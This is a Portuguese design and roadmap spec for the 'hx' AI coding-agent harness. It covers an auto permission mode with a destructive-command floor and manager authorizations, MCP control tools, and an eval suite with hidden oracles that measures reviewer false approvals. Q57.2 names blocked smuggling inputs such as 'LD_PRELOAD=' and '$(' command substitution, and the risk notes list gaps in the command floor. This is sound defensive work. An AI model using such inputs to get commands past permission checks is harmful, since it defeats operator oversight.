- **Origem:** pedido do operador (2026-10-05): "Ajuste para os projetos poderem rodar com automode, tem como fazer isso, fazendo com que comandos destrutivos precisem de permissão." Revisão do operador no mesmo dia: "Eu não quero ter que aprovar permissões, apenas um automode está bom para mim, os agentes mais inteligentes deveriam ter a liberdade de rodar os comandos necessários ou autorizar os comandos necessários para completar tarefas." (Q53 e Q54 estão em outras branches; ordem de merge Q53 → Q54 → Q55.)
- **Problema:** só havia `strict` (allowlist + hooks negam) e `--unsafe-yolo`. Fora da allowlist o agente recebia `BLOCKED: … Ask the human to authorize it.`, sem canal para isso.
- **Proposta (entregue, [ADR-0024](../adr/ADR-0024-modo-de-permissao-auto-agentes-decidem-dentro-do-jail-e-de-um-piso-deterministico.md)):** (1) `[permissions] mode = "strict" | "auto"` (padrão `strict`), `hx run|resume --permission-mode`, no `hx doctor`. (2) No `auto`: piso que ninguém autoriza; destrutivo só para perfil com `authority: true` (o `manager`) ou com autorização dele; allowlisted e o resto rodam direto (A50, A54). (3) `authorize(agent, pattern, reason)` do gerente; o filho bloqueado relata e a próxima delegação passa (A52, A53). (4) Sem gerente (workflow, workers): destrutivo BLOCKED com explicação (A55). (5) Eventos `auto_command`/`auto_blocked`/`authorization_granted`, `authorizations.jsonl` e `hx authorizations [--run] [--json]` (A56). (6) Fora do jail, aviso `auto_without_jail` (A51). (7) Texto para o modelo por papel (A56).
- **Arquivos:** `src/permissions/{policy,auto,commands,paths,mode}.ts` (novos), `src/cli-commands/authorizations.ts` (novo), `src/hooks/registry.ts`, `src/kernel/loop.ts`, `src/tools/{shell,registry}.ts`, `src/subagents/profiles.ts`, `src/orchestrator/machine.ts`, `src/prompts/run-context.ts`, `src/config/index.ts`, `src/cli.ts`, `.ai/hooks/{security_monitor,protected_paths}.ts`, `.ai/agents/manager.md`
- **Esforço** M · **Risco** o piso olha tokens, não semântica (script do projeto chamado por comando benigno); fora do jail a barreira é só o piso; o gerente pode autorizar largo demais (§12.2) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q55.1 | `[permissions].mode` lido pelo loader (inválido falha) e mostrado no `hx doctor` (texto e `permissoes` no `--json`); `--permission-mode` sobrepõe e inválido sai 2; padrão `strict` mantém a suíte do shell verde, sem evento `auto_*`, e o BLOCKED diz como o operador libera | `test/cli/permissions.test.ts` "Q55.1"; `test/orchestrator/permissions-auto.test.ts` "Q55.1"; `test/tools/shell.test.ts`; `test/hooks/security-monitor.test.ts` |
| Q55.2 | Classificador por tabela: cada item do piso nega para todos (mesmo autoridade e autorizado), também em `write_file`/`read_file`; leitura fora da raiz com comando só-leitura passa; cada família destrutiva nega sem autoridade e passa com ela; autorização por tokens exatos/`*`/`path:<glob>`, por agente, cobrindo cada parte; `ask` de hook conta como destrutivo; allowlisted e benigno rodam | `test/permissions/policy.test.ts` |
| Q55.3 | Workflow em `auto`: benigno fora da allowlist roda com `auto_command`; destrutivo de agente sem autoridade e sem gerente é BLOCKED (`auto_blocked`, nada executa); fora do jail o report traz `auto_without_jail` | `test/orchestrator/permissions-auto.test.ts` "Q55.3" |
| Q55.4 | Perfil com autoridade roda o destrutivo (`authorizedBy: authority`); o piso o bloqueia mesmo assim | `test/orchestrator/permissions-auto.test.ts` "Q55.4" |
| Q55.5 | `--agentic`: filho bloqueado com `needs authorization from the manager`; `authorize` do gerente (recusa piso) e nova delegação → roda com `authorizedBy: manager:g1`; `authorization_granted` e `authorizations.jsonl`; workers usam a política sem gerente; `authorize` só para autoridade e só no `auto` | `test/orchestrator/permissions-auto.test.ts` "Q55.5" |
| Q55.6 | `hx authorizations [--run] [--json]` lista as autorizações, da mais nova, só leitura | `test/cli/permissions.test.ts` "Q55.6" |
| Q55.7 | O `<run_context>` do `auto` muda por papel (autoridade, filho com gerente, sem gerente), em inglês; o strict não muda o texto | `test/prompts/run-context.test.ts` "Q55" |
| Q55.8 | ADR-0024, Q55 com A50–A56 na §4.1 e o HANDOFF atualizado | `bun src/cli.ts wiki lint` sem erro |
| Q55.9 | `bun run check` verde; CI verde | `gh run list --branch feat/modo-auto-aprovacao` |

### Onda 15 — MCP como plano de controle assíncrono

#### Q56 · Controle assíncrono do hx pelo MCP
- **Origem:** decisão do operador (2026-10-05) depois do uso real: `hx__implement` segurava a sessão por 10–40 min e o run morria quando a sessão reiniciava (3 vezes no dia); o registro do projeto (`ai-jail -- hx mcp`) caía com `CONNECTION_CLOSED`.
- **Proposta (entregue):** servidor fora do jail (A57) com `hx_start`/`hx_status`/`hx_wait`/`hx_report`/`hx_runs`/`hx_interrupt`; o run é `hx run --run-id <id>` destacado (A58, A59); [ADR-0025](../adr/ADR-0025-mcp-do-hx-como-plano-de-controle-assincrono-fora-do-jail.md).
- **Arquivos:** `src/mcp/control.ts`, `src/mcp/control-tools.ts`, `src/mcp/server.ts`, `src/orchestrator/machine.ts` (`opts.runId`), `src/cli.ts` (`--run-id`, `doctor`), `.mcp.json`
- **Esforço** M · **Risco** §12.2 · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q56.1 | `hx run --run-id <id>` grava o run com esse id; id inválido é recusado antes de qualquer efeito | `test/orchestrator/run-id.test.ts`; `test/cli.test.ts` "Q56.1" |
| Q56.2 | `hx_start` devolve o runId em < 2 s com o run destacado; o run sobrevive à morte de quem o lançou e outra instância lê o fim | `test/mcp/control.test.ts` "Q56.2" (processo real, run falso) |
| Q56.3 | `tools/list` expõe as 6 ferramentas (descrição em inglês, schema); ciclo `hx_start` → `hx_wait` → `hx_report` → `hx_runs` por JSON-RPC; argumento faltando vira `isError` | `test/mcp/server.test.ts` "Q56.3" |
| Q56.4 | `hx_wait` volta no fim ou no prazo; `hx_report` só depois do fim; `hx_interrupt` dá `halted_user` e é idempotente | `test/mcp/control.test.ts` "Q56.4" |
| Q56.5 | `hx_runs` acha runs do projeto e dos worktrees, com branch, mais novo primeiro | `test/mcp/control.test.ts` "Q56.5" |
| Q56.6 | Pasta relativa ou sem git recusada; run que morre antes de começar devolve o motivo e não deixa pasta; tarefa com metacaracteres chega literal | `test/mcp/control.test.ts` "Q56.6" |
| Q56.7 | `.mcp.json` roda o servidor fora do jail; `doctor` explica | `test/cli.test.ts` "Q56.7" e "hx doctor imprime a fiação" |
| Q56.8 | Ponta a ponta com o `hx run` real: `hx_start` em ~100 ms, run com o id dado até `halted_llm_error` (chave inválida) | execução manual de 2026-10-05 (registrada no antigo HANDOFF; hoje em [Estado atual do hx](../concepts/estado-atual-do-hx.md)) |
| Q56.9 | `bun run check` verde; CI verde no GitHub | `gh run list --branch feat/mcp-assincrono` |

### Onda 16 — lições dos runs reais do observatório

#### Q57 · Trabalho escrito não se perde no limite; comando e arquivos de rascunho
- **Origem:** runs reais do projeto observatório (pasta de runs dele, 2026-10-04/05). F3c e F3d-1 terminaram `halted_max_iterations`/`halted_no_progress` depois de o implementador já ter escrito a maior parte do código, sem os portões rodarem; agentes rodaram `FORCE_COLOR=0 bun test` e receberam BLOCKED no strict; arquivos de depuração (ex.: um scratch.test.ts em test/, "arquivo temporário sem testes") chegaram a commits; o Sonnet 5 leu 30+ arquivos antes da primeira edição e bateu `exploration_limit`.
- **Proposta (entregue):** (1) IMPLEMENT no limite com mudança no working tree vai aos portões (A61). (2) Atribuições `FORCE_COLOR`/`NO_COLOR`/`CI`/`TERM` antes de comando liberado (A62). (3) Revisor vê os arquivos novos e recusa os desnecessários; aviso `stray_file_suspect` (A63). (4) Escrita cedo: perfil e aviso de exploração em 8 (A64).
- **Arquivos:** `src/workflows/implement.ts`, `src/tools/shell.ts`, `src/prompts/review.ts`, `src/orchestrator/handoff.ts`, `src/orchestrator/machine.ts` (`review`), `src/kernel/compaction.ts`, `.ai/agents/{main,implementer,reviewer}.md`, `config.toml`
- **Esforço** P · **Risco** §12.2 · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q57.1 | IMPLEMENT parado por `max_iterations`/`exploration_limit` com diff novo roda os portões: verde → REVIEW com `implement_limit_salvaged`, vermelho → CORRECT; sem diff novo, git falhando ou `repetition_limit` → `halted_no_progress` sem portões | `test/workflows/runner.test.ts` "Q57.1a–e" (agente falso); `test/orchestrator/e2e-fake-llm.test.ts` "Q57.1" (LLM roteirizado, repo git real) |
| Q57.2 | No strict, `FORCE_COLOR`/`NO_COLOR`/`CI`/`TERM` com valor simples prefixam comando liberado; `PATH=`, `LD_PRELOAD=`, `$(`/crase, valor com `/` ou `:` ou > 32 caracteres, minúsculas, atribuição sozinha e comando não liberado seguem BLOCKED | `test/tools/shell.test.ts` "Q57.2" |
| Q57.3 | O pedido ao revisor traz `## New untracked files` com os arquivos novos; o perfil do revisor (inglês) manda recusar os desnecessários e o do implementador/main manda apagá-los; o VALIDATE emite `stray_file_suspect` uma vez por arquivo suspeito | `test/prompts/review.test.ts` "Q57.3"; `test/workflows/runner.test.ts` "Q57.3"; `test/orchestrator/e2e-fake-llm.test.ts` "Q57.3"; `test/subagents/profiles.test.ts` "Q57.3" |
| Q57.4 | `main` e `implementer` (inglês) pedem a primeira edição depois de ler só o que a tarefa aponta; `exploration_nudge_after` padrão 8 (era 12), `exploration_stop_after` 20 | `test/subagents/profiles.test.ts` "Q57.4"; `test/kernel/loop.test.ts` e `test/config.test.ts` (defaults) |
| Q57.5 | Q57 com A61–A64 na §4.1, riscos na §12.2 e o HANDOFF atualizado | `bun src/cli.ts wiki lint` sem erro |
| Q57.6 | `bun run check` verde; CI verde no GitHub | `gh run list --branch feat/melhorias-f3c` |
### Onda 17 — streaming recusado pelo provedor

#### Q58 · 400 de `stream_options` não derruba a delegação
- **Origem:** run `20261006T003651-79e48c` (observatório F3e, 2026-10-05): `delegate` ao researcher (`gpt-oss-120b-medium`) morreu com `HTTP 400 … stream_options can only be set if stream is true`, sem cair na cadeia `gpt-oss-120b-medium → claude-haiku-4-5-20251001`.
- **Proposta (entregue):** A67.
- **Arquivos:** `src/kernel/llm.ts`, `test/kernel/llm.test.ts`
- **Esforço** P · **Risco** a detecção é por texto da mensagem do provedor (§12.2) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q58.1 | Com o 400 de `stream_options`, o mesmo modelo é chamado de novo sem `stream`/`stream_options`; quem pediu stream recebe o texto inteiro; a próxima chamada ao modelo já vai sem stream | `test/kernel/llm.test.ts` "stream recusado pelo provedor" |
| Q58.2 | Se o modelo falha também sem stream, a chamada cai na cadeia de fallback | `test/kernel/llm.test.ts` "…cai na cadeia de fallback" |
| Q58.3 | `bun run check` verde; CI verde no GitHub | `gh run list --branch fix/stream-options-gpt-oss` |
### Onda 18 — suíte de eval com tarefas reais do observatório

#### Q59 · Suíte `observatorio`: casos reais empacotados e aprovação falsa medida por tentativa
- **Origem:** pedido do operador (2026-10-05): o caso 08 da smoke teve 3 tentativas `completed` com o revisor aprovando e o oráculo reprovando (§8.1, M2); no mesmo dia, o os-study-planner deixou de ser o projeto de teste do hx. Escopo final: congelar a smoke, construir 3–4 casos a partir de tarefas reais do observatório com o histórico delas e medir a aprovação falsa por tentativa.
- **Proposta (entregue):** (1) `reviewApproved`/`falseApproval` por tentativa e `falseApprovals` no resumo; run, diff e oráculo arquivados (A71). (2) Caso empacotado `repo/` + `oracle/` + `reference/` + `origin` (A72) e `--check-oracles` que também exige passe na referência. (3) Três casos — `01-runs-reais` (F1b), `02-api-de-runs` (F2), `03-payload-api` (F3d-3, API) — com oráculo pelo contrato (A73, A74). (4) `hx eval` volta a rodar o agente real sob a trava da Q48 (A70). (5) Testes do hx que dependem do checkout do os-study-planner pulam com o motivo no nome.
- **Arquivos:** `src/eval/{agent,runner,summary,suite,types,workspace}.ts`, `src/cli-commands/eval.ts`, `evals/observatorio/**`, `evals/.gitignore`, `bunfig.toml`, `test/eval/{observatorio,runner,summary,oracle-failures,cases,oracles}.test.ts`, `test/eval/oracle-helpers.ts`, `evals/baselines/baseline-observatorio-50b2f1b.json`
- **Esforço** M · **Risco** §12.2 · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q59.1 | Suíte `observatorio` com 3 casos; cada oráculo falha na árvore inicial (pelos testes ocultos) e passa com a referência; solução parcial e fixture editada são reprovadas | `bun src/cli.ts eval observatorio --check-oracles`; `test/eval/observatorio.test.ts` |
| Q59.2 | Primeiro baseline da suíte gravado; suíte smoke e baselines antigos intactos | `evals/baselines/baseline-observatorio-50b2f1b.json`; `git diff main -- evals/smoke evals/baselines/baseline-df34c2d.json evals/baselines/baseline-f05ae73.json` vazio |
| Q59.3 | Toda tentativa registra o veredito do revisor e a aprovação falsa; o resumo as conta | `test/eval/runner.test.ts` "Q59/M2"; `test/eval/summary.test.ts` "Q59/M2"; campo `falseApproval` no baseline |
| Q59.4 | Sem o checkout do os-study-planner, os testes da smoke pulam com o motivo, sem falhar | `HX_EVAL_REPOS=/tmp/sem-repos bun test test/eval` → 0 falhas, nome do bloco com "[pulado: checkout do os-study-planner ausente …]" |
| Q59.5 | `hx eval` com o agente real roda sob a trava da Q48 | `test/eval/runner.test.ts` "Q59/A70"; baseline com tokens > 0 |
| Q59.6 | Q59 com A70–A74, §8.2, `evals/README.md` e HANDOFF atualizados | `bun src/cli.ts wiki lint` sem erro |
| Q59.7 | `bun run check` verde; CI verde no GitHub | `gh run list --branch feat/eval-observatorio` |

### Onda 19 — cota esgotada não é repedida

#### Q60 · 429 de cota esgotada fica lembrado como o `model_not_found`
- **Origem:** baseline da Q59 (2026-10-05): com a conta do Codex sem cota, o proxy devolvia 429 `usage_limit_reached` para `gpt-5.6-terra` e o revisor caía no `claude-sonnet-5` depois de repedir o primário em toda chamada.
- **Proposta (entregue):** A75.
- **Arquivos:** `src/kernel/llm.ts`, `test/kernel/llm-medicao.test.ts`
- **Esforço** P · **Risco** a detecção é por texto da mensagem do provedor (§12.2) · **P2** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q60.1 | Depois de um 429 de cota esgotada, as chamadas seguintes vão direto ao fallback por 15 min; passado o prazo, o modelo primário volta a ser pedido | `test/kernel/llm-medicao.test.ts` "Q60: 429 de cota esgotada…" |
| Q60.2 | Um 429 comum (rate limit) cai no fallback só naquela chamada; a seguinte pede o primário de novo | `test/kernel/llm-medicao.test.ts` "Q60: 429 de rate limit…" |
| Q60.3 | `bun run check` verde; CI verde no GitHub | `gh run list --branch worktree-quota-429` (run 37400568310) |

### Onda 20 — suíte observatorio ampliada e pendências medidas

#### Q61 · Seis casos, portão que vê teste vermelho, revisor que sempre dá veredito
- **Origem:** riscos da Q59 (§9): suíte no teto (3 casos, k=1), revisor sem veredito no caso 03, solução escondida legível com backend local.
- **Proposta (entregue):** A76–A79.
- **Arquivos:** `evals/observatorio/{04-evals-api,05-agregados-alertas,06-proxy}/`, `evals/observatorio/lib.sh`, `evals/README.md`, `src/eval/runner.ts`, `src/kernel/loop.ts`, `src/subagents/profiles.ts`, `.ai/agents/reviewer.md`, testes em `test/eval/` e `test/kernel/loop.test.ts`
- **Esforço** M · **Risco** oráculos novos injustos (A73) → cada um prova falha no início, passe na referência e reprova uma solução parcial · **P1** · **Implementado, exceto Q61.5** — o baseline k=3 parou em 7 de 18 tentativas (7 PASS: 01 e 02 inteiros e 03 #1, todas com `claude-sonnet-5-5` como main) porque o CLIProxy tirou o `claude-sonnet-5-5` do catálogo em 2026-10-06; com o fallback `claude-sonnet-5` o baseline misturaria dois modelos. Retoma quando o modelo voltar

| # | Critério | Como se verifica |
|---|---|---|
| Q61.1 | Seis casos; cada oráculo falha na árvore inicial e passa na referência com todos os testes da sala verdes | `bun src/cli.ts eval observatorio --check-oracles`; `test/eval/observatorio.test.ts` |
| Q61.2 | Teste vermelho do agente reprova o portão mesmo com verdes acima do mínimo | `test/eval/observatorio.test.ts` "Q61: teste vermelho…" |
| Q61.3 | No limite de iterações o revisor recebe um turno final sem ferramentas e devolve o veredito; perfil sem a marca segue saindo por `max_iterations` | `test/kernel/loop.test.ts` "Q61" |
| Q61.4 | Caso com `reference/` não roda com backend `local`; com o jail roda | `test/eval/oracle-failures.test.ts` "Q61" |
| Q61.5 | Baseline novo da suíte com k=3 gravado (**feito**: Baseline k=3 gravado (2026-10-08): `evals/baselines/baseline-observatorio-ff451f3.json` — 6 casos × 3 = 18 tentativas válidas, pass@1 55,6% (10 passes, 9 limpos), passK 2/6, **6 falsas aprovações** do revisor, US$ 9,70 (US$ 0,97 por resolvido), cache 86,4%, 3 falhas de classe `agent`. Referência "antes" dos perfis novos (`4f87aef`)) | `evals/baselines/baseline-observatorio-<sha>.json` (§8.2) |
| Q61.6 | `bun run check` verde; CI verde no GitHub | `gh run list --branch worktree-evals-ampliar` |

#### Q62 · Pendências condicionadas medidas com dado real
- **Origem:** pedido do operador (2026-10-06) de resolver as pendências da SPEC-0013.
- **Proposta (entregue):** A80. Nenhum gatilho disparou; os itens fechados levam o marcador **Fechado com dado (Q62)** e a §11 traz os números.
- **Arquivos:** esta spec, `evals/tools/gatilhos-q62/`
- **Esforço** P · **Risco** a amostra é de um operador e de três projetos · **P2** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q62.1 | Cada item condicionado com número medido, amostra e veredito | §11 e A80 |
| Q62.2 | Números reproduzíveis | `python3 evals/tools/gatilhos-q62/medir.py` (edit_file ERROR combinado 1,47%) |

## 7. Ondas e trilhas

Regras: cada trilha é uma tarefa de subagente em worktree próprio (ADR-0014), no
formato TAREFA.md, com os critérios `Qnn.k` herdados. Trilhas de uma onda não
compartilham arquivos; dentro da trilha a ordem é sequencial; toda trilha fecha com
`bun run check`. Arquivos de teste seguem o arquivo-fonte da trilha. "→ depois de Tn"
indica merge ordenado dentro da onda (dependência de interface, não de arquivo).

### Onda 1 — P0: verdade, segurança, custo e falhas

| Trilha | Itens (ordem) | Arquivos exclusivos |
|---|---|---|
| W1-T1 **dona do loop** | Q03 (loop + `effect`) → Q09 (os 2 emits) | `src/kernel/loop.ts`, `src/tools/registry.ts`; testes `test/kernel/loop.test.ts`, `test/tools/registry.test.ts` |
| W1-T2 workflow | Q01 → Q02 → Q08 | `src/workflows/implement.ts`, `src/workflows/runner.ts`, `src/workflows/types.ts`, `src/orchestrator/machine.ts`, `src/kernel/runners.ts`, `src/kernel/preflight.ts` (novo); testes `test/workflows/*`, `test/orchestrator/*`, `test/kernel/preflight.test.ts` |
| W1-T3 shell/ops | Q04 → Q05 → Q03 (`effect` do `run_command`, → depois de W1-T1) | `src/tools/shell.ts`, `src/operations/local.ts`, `src/operations/jail.ts`, `src/operations/container.ts`; testes `test/tools/shell.test.ts`, `test/operations/*` |
| W1-T4 llm/custo | Q07 → Q06 | `src/kernel/llm.ts`, `src/kernel/models.ts`, `src/kernel/budget.ts`, `src/cli-commands/init.ts`, `src/cli.ts`, `docs/adr/ADR-0011-*.md`; testes `test/kernel/{llm,fallback,models,budget}.test.ts`, `test/cli.test.ts`, `test/cli-commands/init.test.ts` |
| W1-T5 redação | Q09 (núcleo) | `src/kernel/events.ts`, `src/kernel/redact.ts` (novo), `src/observability/langfuse.ts`, `src/workers/runner.ts`; testes `test/kernel/events*.test.ts`, `test/observability/*`, `test/workers/runner.test.ts` |

**Critério de saída da onda 1:** (1) todos os critérios Q01–Q09 verdes por teste;
(2) `bun run check` verde no `main` após os 5 merges; (3) um `hx run` real no
os-study-planner (com CLIProxy autenticado — operação do operador) tem
`spend.usdEquivalent > 0`, `jq 'select(.input)' events.jsonl` vazio, e com o proxy
derrubado o report traz `failureClass = provider`; (4) a emenda ao ADR-0011 está
mergeada. Sem (3) por falta de proxy, a onda fecha com e2e de LLM falso e (3) vira
pré-condição da onda 2.

### Onda 2 — medir

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W2-T1 eval | Q11 | `src/eval/*` (novo), `src/cli-commands/eval.ts` (novo), `evals/` (novo), `evals/baselines/` (novo); testes `test/eval/*` |
| W2-T2 llm/cache | Q12 → Q13 | `src/kernel/llm.ts`, `src/kernel/tape.ts` (novo), `src/kernel/budget.ts`; testes `test/kernel/{llm,tape,budget}.test.ts`, e o teste-snapshot Q12.2 em `test/kernel/prefix.test.ts` (novo — não toca `loop.test.ts`) |
| W2-T3 cli/doctor | Q10 → Q14 → dispatch de `eval`/`stats` (→ depois de W2-T1) | `src/cli.ts`, `src/cli-commands/stats.ts` (novo), `src/orchestrator/machine.ts`, `src/skills/*`, `src/config/index.ts`, `.ai/agents/*.md`; testes `test/cli.test.ts`, `test/cli-commands/stats.test.ts`, `test/orchestrator/e2e-fake-llm.test.ts` |
| W2-T4 subagentes | Q15 | `src/tools/subagent.ts`, `src/tools/team.ts`, `src/hooks/registry.ts`; testes `test/tools/{subagent,team}.test.ts`, `test/hooks/registry.test.ts` |

Nenhuma trilha da onda 2 toca `src/kernel/loop.ts`.

**Critério de saída da onda 2:** baseline k=3 das 5 salas versionado em `evals/baselines/`
(Q11.7) com intervalo bootstrap; `hx eval smoke --check-oracles` falha nas 5 tarefas
no repo inicial (Q11.2); `cacheHitRate` presente no report (ou L6 fechada
negativamente, Q12.3); `bun run check` verde.

### Onda 3 — robustez do loop (cada item medido contra o baseline)

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W3-T1 **dona do loop** | Q16 → Q19 (parse) → Q17 (loop, → depois de W3-T2) → Q18 → Q20 (loop, → depois de W3-T4) | `src/kernel/loop.ts`, `src/kernel/repetition.ts` (novo), `src/subagents/profiles.ts`; testes `test/kernel/{loop,repetition}.test.ts`, `test/subagents/profiles.test.ts` |
| W3-T2 llm | Q17 (`finishReason`) | `src/kernel/llm.ts`; `test/kernel/llm.test.ts` |
| W3-T3 hooks | Q19 (registry/loader) | `src/hooks/registry.ts`, `src/hooks/loader.ts`; `test/hooks/*` |
| W3-T4 ops/tools | Q20 (sinal e deadline) | `src/operations/*.ts`, `src/tools/registry.ts`, `src/tools/shell.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`; `test/operations/*`, `test/tools/*` |
| W3-T5 workflow | Q21 → Q22 → Q23 | `src/validation/gates.ts`, `src/workflows/implement.ts`, `src/workflows/runner.ts`, `src/orchestrator/machine.ts`, `src/orchestrator/handoff.ts` (novo); `test/validation/*`, `test/workflows/*`, `test/orchestrator/*` |

**Critério de saída da onda 3:** A×B contra o baseline (k=3) sem regressão de pass@1
fora do ruído; custo por tarefa resolvida reportado; `halted_no_progress` +
`repetition_limit` + `time_limit` aparecem com `failureClass` correto nos testes;
`bun run check` verde.

### Onda 4 — durável e P2 condicionados

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W4-T1 **dona do loop** + fs | Q27 → Q26 (checagem; cascata só com dado) → Q29 (só com dado) → Q33 (só com dado) | `src/kernel/loop.ts`, `src/tools/fs.ts`; `test/kernel/loop.test.ts`, `test/tools/fs.test.ts` |
| W4-T2 permissões | Q28 (shell/registry) | `src/tools/shell.ts`, `src/tools/registry.ts`; `test/tools/{shell,registry}.test.ts` |
| W4-T3 durável | Q24 → Q25 → Q28 (flag `--unsafe-yolo`, → depois de W4-T2) | `src/orchestrator/machine.ts`, `src/workflows/runner.ts`, `src/kernel/snapshot.ts` (novo), `src/cli.ts`; `test/workflows/*`, `test/kernel/snapshot.test.ts`, `test/cli.test.ts` |
| W4-T4 isolamento | Q30 | `src/tools/team.ts`, `src/operations/worktree.ts` (novo); `test/tools/team.test.ts` |
| W4-T5 backend | Q31 (após decisão do operador) | `src/config/index.ts`, `src/cli-commands/init.ts`; `test/config.test.ts`, `test/cli-commands/init.test.ts` |
| W4-T6 hooks do projeto | Q32 | `.ai/hooks/*`, `package.json`, `biome.json`; `test/hooks/security-monitor.test.ts` (novo) |

**Critério de saída da onda 4:** Q24.1–Q24.3 verdes; um run real abortado na
IMPLEMENT é retomado e concluído; itens condicionados (Q26 cascata, Q29, Q33) têm no
PR o relatório A×B que os justifica ou são registrados como "não entra" com o
número; `bun run check` verde.

### Onda 5 — backlog P3

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W5-T1 | Q34 | `src/tools/subagent.ts`, `src/tools/team.ts`, `src/subagents/profiles.ts` |
| W5-T2 | Q35 | `src/kernel/compaction.ts` |
| W5-T3 | Q37 → Q36 (só com gatilho §11) | `src/config/index.ts`, `src/orchestrator/machine.ts`, `src/workflows/implement.ts` |
| W5-T4 | Q38 (sozinho: G e fronteira de segurança) | `src/operations/jail.ts`, `src/workers/runner.ts` |
| W5-T5 | Q39 | `src/cli-commands/stats.ts` |

**Critério de saída da onda 5:** cada item com seus critérios verdes ou adiado com
gatilho registrado; nenhum regride a suíte.

### Onda 6 — coexistência wiki × ai-memory × compactação × cache × ai-jail

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W6-T1 wiki/git | Q40 (feito) | `src/workflows/wiki.ts`, `src/workflows/spec.ts`; `test/workflows/wiki-git.test.ts` |
| W6-T2 memória | Q43 (feito, com Q43.5) | `src/memory/exporter.ts`, `src/cli.ts` (só `doctor`), `src/orchestrator/machine.ts` (só a fiação do exportador); `test/memory/exporter.test.ts`, `test/cli.test.ts` |
| W6-T3 guarda | Q42 (feito) | `test/kernel/compaction-wiki.test.ts` |
| W6-T4 docs | Q47 (feito) | `docs/adr/ADR-0021-*.md`, `AGENTS.md` (até 2026-10-06 em .ai/) |
| W6-T5 cache | Q41 (após Q12) | `src/wiki/briefing.ts`, `src/orchestrator/machine.ts` (`contextBlock`) |
| — | Q44 (feito, após Q31), Q45 (com Q24, W4-T3), Q46 (com dado) | ver cada item |

W6-T1 a W6-T4 não tocam `src/kernel/loop.ts`, `llm.ts`, `budget.ts`, `src/tools/` nem
`src/eval/`, então rodam em paralelo à onda 2. W6-T5 compartilha `machine.ts` com a W2-T3 e
só começa depois dela.

**Critério de saída da onda 6:** Q40.1–Q40.4, Q42.1–Q42.3, Q43.1–Q43.5, Q44 (menos Q44.2, run
real), Q47.1–Q47.2 verdes; `bun run check` verde; Q41 e Q46 com gatilho registrado na §11.
**Cumprido** em `7896c4d`.

### Onda 7 — governança de recursos da máquina

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W7-T1 recursos | Q48 (feito) | `src/kernel/resources.ts`; `src/cli.ts` (governo dos comandos pesados e `doctor`), `src/workflows/runner.ts` (admissão e OOM), `src/orchestrator/machine.ts` (fiação), `src/config/index.ts` (`[resources]`) |

Não toca `src/kernel/loop.ts` (D6), `llm.ts` nem `src/tools/`.

### Onda 8 — ciclo de vida da memória do ai-memory

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| W8-T1 memória | Q49 (feito) | `src/memory/`, `src/cli-commands/memory.ts`; `src/config/index.ts` (`[memory]`), `src/orchestrator/machine.ts` (fiação), `src/cli.ts` (`hx memory`, `flushMemory`, doctor) |

Não toca `src/workflows/` (A25: o fechamento vive no `run_end`, não no `wikiCloseout`).

### Onda 9 — rede como permissão do perfil

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| NET rede por perfil | Q50 (feito) | `src/tools/web.ts` (novo), `src/operations/jail.ts` (`jailArgv`), `src/subagents/profiles.ts`, `src/workers/{profiles,config,capabilities,runner}.ts`; `src/orchestrator/machine.ts` (fiação), `src/cli.ts` (doctor), `src/observability/langfuse.ts` |

Não toca `src/kernel/loop.ts` (D6): as ferramentas de rede são `Tool` comuns e o registro vem delas.

### Onda 10 — limite de inatividade separado do tempo total

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| IDLE inatividade | Q51 (feito) | `src/kernel/idle.ts` (novo), `src/kernel/budget.ts`, `src/config/index.ts` (`[budget]`, `[budget_agentic]`), `src/workflows/{runner,types}.ts`, `src/orchestrator/machine.ts` (fiação), `src/prompts/run-context.ts`, `src/cli.ts` (doctor) |

Não toca `src/kernel/loop.ts` (D6): o watchdog vê o `EventLog` e para o run pelo `AbortController` do S1.

### Onda 11 — modo agêntico honesto

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| AG agêntico honesto | Q52 (feito) | `src/orchestrator/agentic-outcome.ts` (novo), `src/tools/agentic.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`, `src/config/index.ts` (`[git]`), `.ai/agents/manager.md`; `src/orchestrator/machine.ts` (`runAgentic`, `finishAgentic`) |

Não toca `src/kernel/loop.ts` (D6) nem `src/kernel/budget.ts`: a regra de fatia é a mesma, só o teto de origem muda.

### Onda 13 — medição por chamada e ruído do proxy

| Trilha | Itens | Arquivos exclusivos |
|---|---|---|
| LLM19 medição e proxy | Q54 (feito) | `src/kernel/llm.ts`, `src/tools/registry.ts`, `src/config/index.ts` (`DEFAULT_FALLBACK_MODELS`), `src/cli.ts` (doctor), `test/cli.test.ts`; `src/kernel/loop.ts` (só o payload do `llm_call`), `src/tools/subagent.ts`, `src/tools/team.ts`, `src/observability/langfuse.ts`, `src/orchestrator/machine.ts` (`onEvent`) |

### 7.1 Matriz trilha × arquivo (fontes compartilhadas entre ondas)

Só arquivos que aparecem em mais de uma trilha **em ondas diferentes**; em cada linha,
no máximo uma trilha por onda.

| Arquivo | Onda 1 | Onda 2 | Onda 3 | Onda 4 | Onda 5 |
|---|---|---|---|---|---|
| `src/kernel/loop.ts` | T1 | — | T1 | T1 | — |
| `src/tools/registry.ts` | T1 | — | T4 | T2 | — |
| `src/tools/shell.ts` | T3 | — | T4 | T2 | — |
| `src/kernel/llm.ts` | T4 | T2 | T2 | — | — |
| `src/kernel/budget.ts` | T4 | T2 | — | — | — |
| `src/orchestrator/machine.ts` | T2 | T3 | T5 | T3 | T3 |
| `src/workflows/implement.ts` | T2 | — | T5 | — | T3 |
| `src/workflows/runner.ts` | T2 | — | T5 | T3 | — |
| `src/cli.ts` | T4 | T3 | — | T3 | — |
| `src/config/index.ts` | — | T3 | — | T5 | T3 |
